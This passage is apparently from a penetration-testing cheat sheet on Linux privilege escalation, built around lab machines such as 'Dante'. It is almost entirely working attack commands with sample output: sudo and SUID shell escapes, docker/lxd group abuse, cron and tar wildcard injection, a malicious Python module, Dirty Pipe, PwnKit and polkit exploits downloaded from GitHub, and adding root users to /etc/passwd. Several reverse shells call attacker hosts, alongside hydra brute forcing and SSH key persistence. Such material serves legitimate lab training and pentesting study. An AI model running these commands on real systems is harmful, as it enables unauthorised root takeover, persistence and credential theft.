| 🔴 Red | High probability (99%) |
| 🟡 Yellow | medium probability (95%) |
| 🟢 Green | General information |

- `[+] [CVE-2021-4034] PwnKit` / `[CVE-2021-3560] Polkit`
- Unusual `SUID files` / `sudo version < 1.8.28`
- `Interesting groups: disk, docker, lxd`
- Password in config / history files

**Look for this in winPEAS output:**
- `CVE-2019-1385`, `CVE-2019-1405`
- `Non-Microsoft services`
- `DLL hijacking paths`
- `Unquoted Service Paths`
- `Permissions on services`

**Sample lse.sh output:**
```
[!] ret060 Can we write to executable paths present in cron jobs........... yes!
/etc/cron.d/2minutes:*/2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz *
```

## 5.3 Observing with pspy (gold — things linPEAS doesn't see)

```bash
cd /tmp; wget http://LHOST/pspy64; chmod +x pspy64; ./pspy64
cd /tmp; wget http://10.10.14.123/pspy64; chmod +x pspy64; ./pspy64
```

Sample output and diagnosis:
```
2026/10/05 22:27:01 CMD: UID=0 PID=14448 | /bin/sh -c mysql -u user -p $PASS
2026/10/05 22:27:01 CMD: UID=0 PID=14448 | /bin/sh -c /bin/bash mysql -u user -p $PASS
```

| Sign                      | Diagnosis                               |
| -------------------------- | ----------------------------------- |
| `UID=0`                    | Runs with root                 |
| `-u user -p pass`          | Plaintext password in command line       |
| `python3 /home/frank/x.py` | root script in user folder → Hijack |

---



# 6. Linux Privilege Escalation

## 6.1 🌳 The main Linux PrivEsc decision tree

```
You are not root
 │
 ├─[1] id / groups → unusual group?
 │        ├── disk → debugfs /dev/sdaX → Reading any file (6.1)
 │        ├── docker → docker run -v /:/mnt → chroot (6.2)
 │        ├── lxd → Create container with root mount (6.3)
 │        └── adm → Reading /var/log
 │
 ├─[2] sudo -l → Special license? (6.4)
 │        ├── (ALL) NOPASSWD: ALL  → sudo su
 │ ├── specified binary → GTFOBins (sudo section)
 │        ├── sudo < 1.8.28       → sudo -u#-1 /bin/bash
 │        └── sudo < 1.9.5p2      → Baron Samedit CVE-2021-3156
 │
 ├─[3] find / -perm -4000 → SUID? (6.5)
 │ ├── famous binary (find,vim,nmap,...) → GTFOBins (suid)
 │        ├── screen 4.5.0 → screen exploit (6.6)
 │ └── custom binary → strings/ltrace → analysis
 │
 ├─[4] getcap -r / → capabilities? (6.7)
 │        └── cap_setuid → python3 os.setuid(0)
 │
 ├─[5] pspy64 → cron/root process? (6.8)
 │ ├── script writable → Enter your code
 │ ├── plaintext password → su / login
 │ ├── import module (PATH/cwd) → Python Library Hijack (6.9)
 │ ├── tar/zip with wildcard → Wildcard Injection (6.10)
 │ └── root script in writable folder → Rewrite (6.8)
 │
 ├─[6] uname -r → Old kernel? (6.11)
 │        ├── 5.8–5.16.11 → Dirty Pipe CVE-2022-0847
 │        ├── < 5.16 → Kernel-independent PwnKit (6.12)
 │        └── linux-exploit-suggester.sh → Suggested CVE
 │
 ├─[7] pkexec --version → Polkit? (6.12)
 │        ├── < 0.120 → PwnKit CVE-2021-4034
 │        └── < 0.119 → CVE-2021-3560 (traitor)
 │
 ├─[8] NFS no_root_squash? → SUID binary from mount (3.6)
 │
 └─[9] Sensitive files? (6.13)
          ├── /etc/passwd writable → Add the root user
          ├── id_rsa / .bash_history / config → creds
          └── chain backup zip → password/source (6.14)
```

## 6.2 Step 0: Basic information

```bash
id
whoami
hostname
uname -a
cat /etc/os-release
cat /proc/version
```

| Expected output | Diagnosis |
|-------------------|--------|
| `uid=1001(user) gid=1001(user) groups=1001(user),6(disk)` | Unusual group → `disk`, `docker`, `lxd`, `adm` |
| `Ubuntu 20.04` | In the vulnerable PwnKit / Polkit list |
| `Linux ... 5.4.0-48-generic` | Check for Dirty Pipe (5.8+). |
| `x86_64` | Most exploits are supported |

**Note:** Always check for unusual groups: `disk`, `docker`, `lxd`, `adm`, `sudo`, `video`, `audio`.

## 6.3 disk group

### 6.3.1 Enumeration

```bash
id    # groups=...,6(disk)
cat /proc/self/mounts | grep sda
ls -la /dev/sda*
```

**Sample output:**
```
uid=1001(user) gid=1001(user) groups=1001(user),6(disk)
/dev/sda5 / ext4 rw,relatime,errors=remount-ro 0 0
brw-rw---- 1 root disk 8, 5 /dev/sda5
```

### 6.3.2 diagnosis

| Sign | Meaning |
|-------|------|
| `disk` group in `id` | Raw disk read/write access |
| `/dev/sda*` with `disk` group | You can read directly |
| Readable `/proc/self/mounts` | You can see the mount point |

### 6.3.3 Exploitation

```bash
# Method 1: debugfs (read file regardless of permission)
debugfs /dev/sda5
  # debugfs: cat /root/flag.txt
  # debugfs: cat /root/.ssh/id_rsa

# Method 2: direct mount
mkdir /tmp/mnt; mount /dev/sda5 /tmp/mnt; cat /tmp/mnt/root/flag.txt

# Method 3: dd + strings
dd if=/dev/sda5 bs=1M 2>/dev/null | strings | grep -i flag
dd if=/dev/sda5 bs=1M 2>/dev/null | strings | grep -i flag
```

**Sample result:**
```
<FLAG>
```

**Why:** The `disk` group gives raw disk access; `debugfs` bypasses the filesystem permission layer and reads the structure directly from on-disk.

## 6.4 docker group

```bash
id    # groups=...,docker
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# Now root on the host filesystem
cat /mnt/root/flag.txt        # or after chroot: cat /root/flag.txt
```

## 6.5 lxd / lxc group

```bash
id    # groups=...,lxd
# Roy Kali: Making Alpine Image
git clone https://github.com/saghul/lxd-alpine-builder; cd lxd-alpine-builder; sudo ./build-alpine
# Transfer the tar.gz to the target, then:
lxc image import ./alpine-*.tar.gz --alias myimage
lxc init myimage ignite -c security.privileged=true
lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
lxc start ignite
lxc exec ignite /bin/sh
  # cat /mnt/root/root/flag.txt
```

## 6.6 sudo misconfiguration

### 6.6.1 Enumeration (continued)

```bash
sudo -l
sudo -V | head -1
sudo -V
```

**Expected output:**

```
User user may run the following commands on HOST:
    (ALL : ALL) ALL
    (root) NOPASSWD: /usr/bin/vim

User margaret may run the following commands:
    (root) NOPASSWD: /usr/bin/vim
    (ALL : ALL) ALL
Sudo version 1.8.27
```

### 6.6.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| `(root) NOPASSWD: /usr/bin/vim` | You can run vim as root |
| `(ALL : ALL) ALL` | Full sudo access |
| `NOPASSWD: /bin/bash` | → `sudo bash` |
| `Sudo version < 1.8.28` | Vulnerable to CVE-2019-14287 |
| `Sudo version < 1.9.5p2` | Vulnerable to Baron Samedit (CVE-2021-3156) |

### 6.6.3 The sudo tree

```
sudo -l output
 ├── (ALL : ALL) ALL / NOPASSWD: ALL → sudo su or sudo bash
 ├── NOPASSWD: /usr/bin/vim → sudo vim -c ':!sh' or :set shell=/bin/sh|:shell
 ├── NOPASSWD: /bin/bash → sudo bash
 ├── NOPASSWD: <binary> → gtfobins.github.io → The sudo section of that binary
 ├── sudo < 1.8.28 → sudo -u#-1 /bin/bash   (UID -1 = root)
 └── sudo < 1.9.5p2 → Baron Samedit (CVE-2021-3156)
```

### 6.6.4 Exploitation (continued)

```bash
# GTFOBins examples for sudo
sudo vim -c ':!/bin/sh'
sudo vim -c ':set shell=/bin/sh' -c ':shell'
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/profile    # Then: !/bin/sh
sudo env /bin/sh
sudo python3 -c 'import os;os.system("/bin/sh")'
sudo -u#-1 /bin/bash      # CVE-2019-14287 (sudo < 1.8.28)

# Baron Samedit test
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # Segfault = Vulnerable
# Exploit:
git clone https://github.com/blasty/CVE-2021-3156; cd CVE-2021-3156; make; ./sudo-hax-me-a-sandwich
```

**Sample result:**
```
root@HOST:/home/user/.tmp# whoami
root
```

### 6.6.5 Why does it work?

- `sudo -u#-1` → UID=-1 is mapped to UID=0 (root) in the system
- GTFOBins → Common binaries that allow shell execution when run with sudo

## 6.7 SUID / SGID

### 6.7.1 Enumeration (continued)

```bash
find / -perm -u=s -type f 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
find / -perm -g=s -type f 2>/dev/null      # SGID
ls -la $(find / -perm -u=s -type f 2>/dev/null)
```

**Expected output:**

```
-rwsr-xr-x 1 root root 68208 Jul 15 2021 /usr/bin/passwd
-rwsr-xr-x 1 root root 166056 Jan 20 2021 /usr/bin/sudo
-rwsr-xr-x 1 root root 43352 Sep 7 2020 /usr/bin/pkexec
-rwsr-sr-x 1 root julian 17K Jun 30 2020 /usr/sbin/readfile (Unknown SUID binary!)
```

| Sign | Diagnosis |
|-------|--------|
| Unknown binary | `readfile` → possibility of overflow |
| `pkexec` | → PwnKit CVE-2021-4034 |
| `find`, `vim`, `nmap` | → GTFOBins |

**GTFOBins check:** `https://gtfobins.github.io/`

### 6.7.2 SUID tree

```
SUID binary found
 ├── find  → find . -exec /bin/sh -p \; -quit
 ├── vim → vim -c ':set shell=/bin/sh' -c ':shell' (or vim.tiny)
 ├── bash  → bash -p
 ├── nmap → nmap --interactive (old version) then !sh
 ├── less → less /etc/passwd then !sh
 ├── awk   → awk 'BEGIN {system("/bin/sh")}'
 ├── cp → Copy/modify /etc/passwd
 ├── nano  → nano → Ctrl+R Ctrl+X → reset; sh 1>&0 2>&0
 ├── env   → env /bin/sh -p
 ├── python→ python -c 'import os;os.setuid(0);os.system("/bin/sh")'
 ├── screen 4.5.0 → Exclusive exploit (6.6)
 └── custom binary → strings/ltrace/strace → If a command is called without an absolute path → PATH hijack
```

### 6.7.3 Exploitation (continued)

```bash
# example find
ls -la /usr/bin/find
# -rwsr-xr-x 1 root root ... /usr/bin/find
find . -exec /bin/sh -p \; -quit

# PATH hijack on a custom binary that calls e.g. "service" without a path
cd /tmp; echo '/bin/bash -p' > service; chmod +x service; export PATH=/tmp:$PATH; /path/to/suid_binary
```

### 6.7.4 Why does it work? (continued)

`find` runs with SUID, so `/bin/sh` which runs with `-exec` also runs with UID root. The `-p` switch prevents accesses from dropping.

## 6.8 Screen 4.5.0 SUID

```bash
find / -perm -u=s -type f 2>/dev/null | grep screen   # /usr/bin/screen version 4.5.0
git clone https://github.com/YasserREED/screen-v4.5.0-priv-escalate
# Compile and run according to the README, then:
/tmp/rootshell
/tmp/rootshell -p
```

## 6.9 Capabilities

```bash
getcap -r / 2>/dev/null
```

**Expected output:**

```
/usr/bin/python3.8 = cap_setuid+ep
/usr/bin/ping = cap_net_raw+ep
```

| Capability                 | Exploit                                                   |
| -------------------------- | ---------------------------------------------------------- |
| `cap_setuid+ep` on python | `python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'` |
| `cap_setuid+ep` on perl   | `perl -e 'use POSIX qw(setuid);setuid(0);exec "/bin/sh";'` |
| `cap_dac_read_search`      | Read any file (eg /etc/shadow)                         |
| `cap_net_raw`              | sniffing                                                   |

## 6.10 Cron Jobs

### 6.10.1 Enumeration (continued)

```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
cat /etc/cron.d/*
crontab -l
ls -la /var/spool/cron/crontabs/
./pspy64      # The best way to discover
```

**Output in Dante:**
```
2026/09/29 22:50:01 CMD: UID=0  PID=26626 | python3 /home/frank/apache_restart.py
```

### 6.10.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| cron job with `UID=0` | Run with root |
| Writable script | You can change it |
| Command with plaintext password | The password is leaked |
| script in a writable directory | You can replace the file |

### 6.10.3 cron tree

```
cron job found (UID=0)
 ├── script writable by you? → echo 'bash -i >& /dev/tcp/LHOST/9999 0>&1' >> script.sh
 ├── script directory writable? → Replace the file
 ├── import Python module? → Library Hijack (6.9)
 ├── tar/zip with *? → Wildcard Injection (6.10)
 └── plaintext password in command? → su with that password
```

### 6.10.4 Exploitation (continued)

```bash
# Writable script
echo 'bash -i >& /dev/tcp/LHOST/9999 0>&1' > /path/to/script.sh
echo 'bash -i >& /dev/tcp/10.10.14.107/9999 0>&1' > /path/to/script.sh
nc -lvnp 9999
```

**Note:** If the cron job can be written on the user script:
```bash
ls -la /path/to/script.sh
# -rwxr-xr-x root root → read only
# -rwxrwxr-x root users → Writable by group
```

**On Dante:** `apache_restart.py` was owned by root and readable, but `import urllib` had → Python Hijack.

### 6.10.5 Why does it work? (continued)

cron job is executed with root user. If the script or directory is writable, you can run your own code.

## 6.11 Python Library/Module Hijacking

### 6.11.1 Enumeration (continued)

```bash
pspy64
ps aux | grep python
cat /home/frank/apache_restart.py
ls -la /home/frank/
```

**Output in Dante:**
```
2026/09/29 22:50:01 CMD: UID=0  PID=26626 | python3 /home/frank/apache_restart.py
```

**Script content:**
```python
import call
import urllib
url = urllib.urlopen(localhost)
...
```

```bash
ls -la /home/frank/apache_restart.py
# -r--r--r-- 1 root root 198 May 19 2020 apache_restart.py
```

### 6.11.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| Python script with **owner root** | Auto run with root |
| `import X` where X is a standard module | Can be hijacked |
| Script directory **writable** by us | The possibility of creating a malicious file |
| cron job with `UID=0` | Run with root |

**Golden tip:** Python searches **first the current directory** for import, then `sys.path`.

### 6.11.3 Exploitation (continued)

```bash
# 1. Check the imported modules in the script
grep "import" /home/frank/apache_restart.py

# 2. Creating a malicious module (eg urllib.py)
cat > /home/frank/urllib.py << 'EOF'
import os, pty, socket
s = socket.socket()
s.connect(("10.10.14.107", 9998))
[os.dup2(s.fileno(), f) for f in (0,1,2)]
pty.spawn("/bin/sh")
EOF

# Version with variable LHOST:
cat > /home/frank/urllib.py << 'EOF'
import os, pty, socket
s = socket.socket(); s.connect(("LHOST", 9998))
[os.dup2(s.fileno(), f) for f in (0,1,2)]
pty.spawn("/bin/sh")
EOF
```

```bash
# 3. Click on Kali listener
nc -lvnp 9998

# 4. wait for cron (every minute)
```

**expected result:**
```
Connection received on 10.10.110.3
root@HOST:~# whoami
root
```

### 6.11.4 Why does it work? (continued)

`sys.path` in Python contains the **current directory** (`.` or `''`) at the beginning. So `import urllib` first finds the `urllib.py` file in `/home/frank/` and not the standard library.

## 6.12 Tar / Wildcard Injection

```bash
cat /etc/cron.d/2minutes
# */2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz *
cd /opt/admin   # where * is executed
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'
echo "echo 'cassie ALL=(root) NOPASSWD: ALL' > /etc/sudoers" > shell.sh
# Wait for cron to run, then:
sudo su
```

## 6.13 Kernel Exploits

### 6.13.1 Enumeration (continued)

```bash
uname -a; cat /proc/version
uname -r
# 5.4.0-48-generic

git clone https://github.com/mzet-/linux-exploit-suggester.git
cd linux-exploit-suggester && ./linux-exploit-suggester.sh

# or direct download
wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh -O /tmp/les.sh
chmod +x /tmp/les.sh
/tmp/les.sh
```

### 6.13.2 Diagnosis (continued)

| Cornell          | Vulnerability                      |
| ------------- | ------------------------------- |
| 5.8 – 5.16.11 | Dirty Pipe (CVE-2022-0847)      |
| 5.15 – 5.19   | nft_object UAF (CVE-2022-32250) |
| 5.12.13       | nft_object UAF (CVE-2022-2586)  |
| 5.8.0-*       | Netfilter OOB (CVE-2021-22555)  |

### 6.13.3 Exploitation — Dirty Pipe (CVE-2022-0847)

**Method 1: Simple exploit**

```bash
wget https://raw.githubusercontent.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit/main/exploit.c -O /tmp/dirty.c
gcc /tmp/dirty.c -o /tmp/dirty
/tmp/dirty
```

**Method 2: ready repo**

```bash
git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits
cd CVE-2022-0847-DirtyPipe-Exploits && ./compile.sh
./exploit-1        # Injection into /etc/passwd
./exploit-2        # SUID hijack
```

**Result:**
```
# whoami
root
```

### 6.13.4 Why does it work? (continued)

Dirty Pipe exploits a bug in **pipe buffers** that allows **writing to read-only files**. Then it changes `/etc/passwd` or sets `SUID`.

## 6.14 Polkit — PwnKit (CVE-2021-4034) and CVE-2021-3560

### 6.12.1 PwnKit (CVE-2021-4034)

#### 6.14.1.1 Enumeration

```bash
# diagnosis
pkexec --version            # < 0.120 → Vulnerable to PwnKit
dpkg -l | grep policykit
rpm -qa | grep polkit
find / -perm -4000 -type f 2>/dev/null | grep pkexec
find / -perm -4000 2>/dev/null | grep pkexec
cat /etc/os-release
```

**Output in Dante:**
```
pkexec version 0.105
```

#### 6.14.1.2 diagnosis

| Sign | Meaning |
|-------|------|
| `pkexec version < 0.120` | **Vulnerable to PwnKit** |
| Existence of `/usr/bin/pkexec` with SUID | The target binary is available |
| Ubuntu 18.04/20.04/21.x | Vulnerable versions |
| Debian 10/11, Fedora, Mint | vulnerable |
| `uname -r` < 5.16 | Vulnerable kernel |

**Important note:** PwnKit is kernel version independent and only depends on Polkit version.

#### 6.14.1.3 Exploitation

```bash
# Method 1: Download PwnKit directly
wget https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -O /tmp/PwnKit
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o /tmp/PwnKit
chmod +x /tmp/PwnKit
/tmp/PwnKit
# whoami → root

# Method 2: Upload from Kali
# On Kali:
wget https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit
python3 -m http.server 9999

# On target:
wget http://10.10.14.107:9999/PwnKit -O /tmp/PwnKit
chmod +x /tmp/PwnKit
/tmp/PwnKit
```

**expected result:**
```
whoami
# root
```

#### 6.14.1.4 Why does it work?

`pkexec` is a binary SUID. PwnKit uses an out-of-bounds write on `pkexec` to bypass `argc=0` and inject its code into memory.

### 6.12.2 Polkit CVE-2021-3560

#### 6.14.2.1 Enumeration (continued)

```bash
dpkg -l | grep policykit-1
pkaction --version
systemctl status polkit
which dbus-send
which gdbus
```

**Output in Dante:**
```
pkaction version 0.105
```

#### 6.14.2.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| Polkit < 0.119 | **vulnerable** |
| Ubuntu 20.04 / Debian 10 / RHEL 8 | Vulnerable versions |
| The polkit service is running | Exploitable |

**Difference with PwnKit:**
- PwnKit → Vulnerability in **pkexec itself**
- CVE-2021-3560 → vulnerability in **polkit service** (race condition)

#### 6.14.2.3 Exploitation (continued)

```bash
# Method 1: With Traitor (recommended) — race condition in polkit service
wget https://github.com/liamg/traitor/releases/download/v0.0.14/traitor-amd64 -O /tmp/traitor
chmod +x /tmp/traitor
/tmp/traitor --exploit polkit:CVE-2021-3560

# Scan all vectors:
/tmp/traitor -a
./traitor
./traitor -a -p
```

**expected result:**
```
[+][polkit:CVE-2021-3560] Polkit version is vulnerable!
[+][polkit:CVE-2021-3560] System is vulnerable!
[+] User 'traitor795' was created with UID (1002)!
[+] Authenticated as traitor795 (1002)!
[+] Authenticated as root!
root@HOST:~#
```

**Note:** If `Text file busy` →

```bash
cp /tmp/traitor /tmp/tr; chmod +x /tmp/tr; ./tr --exploit polkit:CVE-2021-3560
```

#### 6.14.2.4 Why does it work? (continued)

polkit has a **race condition**: when a request to create a user with UID=0 is sent and it is killed at the exact time, polkit thinks the user has been created and gives it UID=0.

## 6.15 Sensitive and writable files

```bash
# Important writable files
find / -writable -type f 2>/dev/null | grep -v -e '^/proc' -e '^/sys'
find / -writable -type d 2>/dev/null | grep -v -e '^/proc' -e '^/sys'
find / -writable -type f 2>/dev/null | grep -v proc | grep -v sys
find / -writable -type d 2>/dev/null | grep -v proc | grep -v sys

# /etc/passwd writable → add root user
openssl passwd -1 -salt x hacker            # create a hash
echo 'hacker:<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker

# Search for creds
cat /etc/shadow 2>/dev/null
cat /etc/sudoers 2>/dev/null
find / -name "id_rsa" 2>/dev/null
find / -name "*.kdbx" 2>/dev/null
find / -name ".bash_history" 2>/dev/null
cat /home/*/.bash_history
grep -rE "password|passwd|secret" /var/www 2>/dev/null
cat /var/www/html/*/wp-config.php 2>/dev/null
# Example: mysql -u balthazar -p TheJoker12345! in .bash_history

# Dante example:
cat /home/user/.bash_history
# mysql -u balthazar -p TheJoker12345!
```

What are you looking for?
- Files in `/etc/` that can be written → `passwd`, `shadow`, `sudoers`
- Scripts that root runs (cron, service)

## 6.16 Chained ZIP Backup

```bash
# Simple method
7z x sitebackup3.zip
zip2john sitebackup3.zip > sitebackup3_hashes.hash
john --wordlist=/usr/share/wordlists/rockyou.txt sitebackup3_hashes.hash
7z x sitebackup3.zip
grep -r -i 'passw' *

# chain
cat /opt/backup/sitebackup* > /tmp/full_backup.zip
unzip -l /tmp/full_backup.zip
head -c 51591 full_backup.zip | strings | tail -n 20
dd if=/tmp/full_backup.zip of=/tmp/cleaned_site.zip bs=1 skip=51591
# crack zip code
fcrackzip -v -D -u -p /usr/share/wordlists/rockyou.txt cleaned_site.zip
zip2john cleaned_site.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
# content
cat ./joomla/configuration.php     # creds DB → su / sudo
su USERNAME
sudo -i
sudo su
```

## 6.17 SSH Key Injection (for persistence/login)

```bash
# on Kali
ssh-keygen -f ./id_rsa -N ""; cat ./id_rsa.pub

# on the target (if you have write access to the user's home)
mkdir -p /home/dev/.ssh
echo "ssh-rsa AAAAB3... kali@kali" > /home/dev/.ssh/authorized_keys
chmod 700 /home/dev/.ssh; chmod 600 /home/dev/.ssh/authorized_keys

# login
chmod 600 id_rsa; ssh -i id_rsa dev@TARGET
ssh -i id_rsa dev@TARGET -L 8000:127.0.0.1:8000
```

## 6.18 FTP id_rsa Harvest

```bash
ftp TARGET
# kiero/kiero
get id_rsa
chmod 600 id_rsa
ssh john@TARGET -i id_rsa
```

## 6.19 Writable Root Script (example Aerospike / asadm)

```bash
ls -al /opt/aerospike/bin/asadm
# -rwxr-xr-x 1 aero aero ... /opt/aerospike/bin/asadm
echo "/bin/bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'" > /opt/aerospike/bin/asadm
```

pspy:

```
2025/12/13 17:24:08 CMD: UID=0 PID=65228 | python2.7 /opt/aerospike/bin/asadm --asinfo-mode -e 'STATUS'
```

---


## 6.20 ENUM & ATTACK

### 6.20.1 A guide to detecting and executing Linux access escalation attacks

### 6.20.2 Step zero: First of all, run these (on the Linux target machine)

| Command                                 | Simple reason                                                          |
| --------------------------------------- | ------------------------------------------------------------------ |
| `id`                                    | See who you are now and what groups you are a member of                               |
| `whoami`                                | See what your username is                                               |
| `uname -a`                              | See what version the kernel is (maybe it's old)                            |
| `cat /etc/passwd`                       | See what users are in the system                                   |
| `ps aux`                                | See what programs are running                                   |
| `crontab -l`                            | See if there is something in your user's timing                         |
| `ls -lah /etc/cron*`                    | See what scripts the system timing (cron) has                  |
| `sudo -l`                               | See what root allows you to do                        |
| `env`                                   | See that the password or password is not hidden in the environment variables                    |
| `cat ~/.bash_history`                   | See what commands they typed in the terminal before (maybe they typed a password) |
| `find / -perm -u=s -type f 2>/dev/null` | Find apps running with root access (SUID)            |
| `find / -writable -type d 2>/dev/null`  | Find folders that you can write to                          |
| `/usr/sbin/getcap -r / 2>/dev/null`     | Find programs that have specific capabilities                  |
| `ls -l /etc/passwd`                     | See if you can edit the user file or not                      |

---

### 6.20.3 Diagnosis table: If you see this → go to this attack

| If ...                                                                                            | What does that mean?                                                                    | Go for which attack?                          |
| ---------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------- | -------------------------------------------- |
| It showed password `env` or `.bash_history` or `.bashrc`                                              | Someone left the password in the file or environment variable                           | **User Trails**                              |
| `ps aux` leaked the password or did you get `tcpdump` which was in the password traffic                                  | A program or network is putting the password in front of your eyes                      | **Service Footprints**                       |
| `cron job` had a script that you can write in its folder                                             | root runs a script every few minutes and you can change that script                     | **Cron Jobs**                                |
| `ls -l /etc/passwd` showed that you (or everyone) can write it                                          | You can manipulate the users file and create a new root user                            | **Writable /etc/passwd**                     |
| `find / -perm -u=s` found a strange program like `find` or `vim` or `less`                           | There is a program that when run, works with root access and you can exploit it.        | **SUID Binaries**                            |
| `getcap` showed that `cap_setuid+ep` is on `perl` or `python`                                      | You can tell the program: "Make me root"                                                | **Capabilities**                             |
| `sudo -l` showed that you can run a special program (like `apt-get` or `tcpdump`) without a root password. | root trusts you to run a program, but that program can escape and give you a root shell | **Sudo Abuse**                               |
| `uname -r` showed that the kernel is very old                                                              | The Linux kernel itself has holes                                                       | **Kernel Exploit**                           |
| It was none of the above                                                                           | Let him find his own tools                                                              | **Automated (linPEAS / unix-privesc-check)** |

---

### 6.20.4 Attack 1: User Trails (finding password in file or environment variable)

**Condition:** `env` or `.bashrc` or `.bash_history` password was shown

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `env` | Look in the environment variables, maybe someone has left the password here |
| **target host** | `cat ~/.bashrc` | See that the password or username is not hidden in the terminal settings |
| **target host** | `cat ~/.bash_history` | Look at what they typed in the terminal before, maybe they typed the root password |
| **target host** | `su - root` | If you find the root password, log in with it |
| **target host** | `whoami` | See if you are rooted now |
| **Kali** | `crunch 6 6 -t Lab%%% > wordlist` | If the password is not complete, make a guess list |
| **Kali** | `hydra -l eve -P wordlist 10.10.10.10 -t 4 ssh -V` | Brute force attack another user |
| **Kali** | `ssh eve@10.10.10.10` | Log in with the cracked password |
| **target host (as eve)** | `sudo -l` | See what power Eve has |
| **target host (as eve)** | `sudo -i` | If it has sudo, root directly |

---

### 6.20.5 Attack 2: Service Footprints (password hunting in the process or network)

**Condition:** You want to see if the programs or the network is revealing the password

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `watch -n 1 "ps aux \| grep pass"` | Check every 1 second to see if there is a process whose password is leaked in the name or argument |
| **target host** | `sudo tcpdump -i lo -A \| grep "pass"` | Listen to the internal traffic of the system (loopback), maybe a program is exchanging passwords in the network |

---

### 6.20.6 Attack 3: Cron Jobs (abuse of timing)

**Condition:** There is a script in cron that root executes, but you can edit that file.

| Where to run it?                | Order                                                                                                          | Simple reason                                                                          |
| ----------------------------- | -------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------- |
| **target host**                 | `ls -lah /etc/cron*`                                                                                           | See what timings are in the system                                               |
| **target host**                 | `grep "CRON" /var/log/syslog`                                                                                  | See which cron jobs are running                                                   |
| **target host**                 | `cat /home/joe/.scripts/user_backups.sh`                                                                       | See what the content of the script is                                                            |
| **target host**                 | `ls -lah /home/joe/.scripts/user_backups.sh`                                                                   | See if you can change this file or not                                      |
| **target host**                 | `echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc 10.10.10.10 1234 >/tmp/f" >> user_backups.sh` | Add a command at the end of the script that when root executes it, it will create a tunnel towards you |
| **Kali**                      | `nc -lnvp 1234`                                                                                                | Listen until root connects to you when cron runs                                     |
| **Target machine (reverse shell)** | `id`                                                                                                           | See if you have root access now                                                   |
| **target host**                 | cat /etc/cron.d/e2scrub_all                                                                                    | The contents and settings of a particular file                                                      |

> 💡 **Why does this work?** Because root runs this script every few minutes. If you can write into it, you're telling root: "Every time you want to run this, give me a shell first!"

---

### 6.20.7 Attack 4: Writable /etc/passwd (creating a new root user)

**Condition:** `ls -l /etc/passwd` indicated that you can write it (eg `rw-rw-rw-`)

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `ls -l /etc/passwd` | Make sure you can write it |
| **target host** | `openssl passwd w00t` | Create a password hash (like a simple encryption) |
| **target host** | `echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd` | Add a new user whose number is zero (i.e. root) |
| **target host** | `su root2` | Log in with a new user |
| **target host** | `id` | See if you have UID=0 or not (i.e. root) |

> 💡 **Why does this work?** Because when the user ID (UID) is zero, Linux thinks you are root. You are creating a new user whose number is zero!

---

### 6.20.8 Attack 5: SUID Binaries (programs with root access)

**Condition:** `find / -perm -u=s` found a strange program like `find` that has SUID flag

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `find / -perm -u=s -type f 2>/dev/null` | Search the entire system, find programs that run with owner (usually root) access |
| **target host** | `ls -asl /usr/bin/passwd` | See if the file has SUID flag (letter s) or not |
| **target host** | `find /home/joe/Desktop -exec "/usr/bin/bash" -p \;` | Use the find command to run bash with root access |
| **target host** | `id` | See if you have effective UID=0 or not |
| **target host** | `whoami` | See if you are rooted now |

> 💡 **Why does this work?** SUID means: "Whoever runs this program, it should be run with the access of the owner of the file (root)." So when you run find (which has SUID) and tell it to start bash, bash will open with root access!

> 🔗 For other apps go to: [GTFOBins](https://gtfobins.org/)

---

### 6.20.9 Attack 6: Capabilities

**Condition:** `getcap` showed that a program like `perl` has the power of `cap_setuid+ep`

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `/usr/sbin/getcap -r / 2>/dev/null` | Look to see which programs have special powers |
| **target host** | `perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'` | Tell perl: "Set my username to zero (root) and then open a shell." |
| **target host** | `id` | See if UID=0 or not |

> 💡 **Why does this work?** `cap_setuid` means: "This program is allowed to change the user number." So tell Perl to set my number to zero (root) and then release!

---

### 6.20.10 Attack 7: Sudo Abuse

**Condition:** `sudo -l` showed that you can run a special program without root password

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **target host** | `sudo -l` | See what programs root allows you to run with sudo |
| **target host** | `sudo apt-get changelog apt` | If `apt-get` was allowed, click this to open less |
| **target host (in less)** | `!/bin/sh` | In less, write `!` and then shell path - less will open a root shell |
| **target host** | `id` | Check if you are rooted or not |
| **target host** | `sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/x.sh -Z root` | If tcpdump is allowed, run a custom script with `-z` as root |

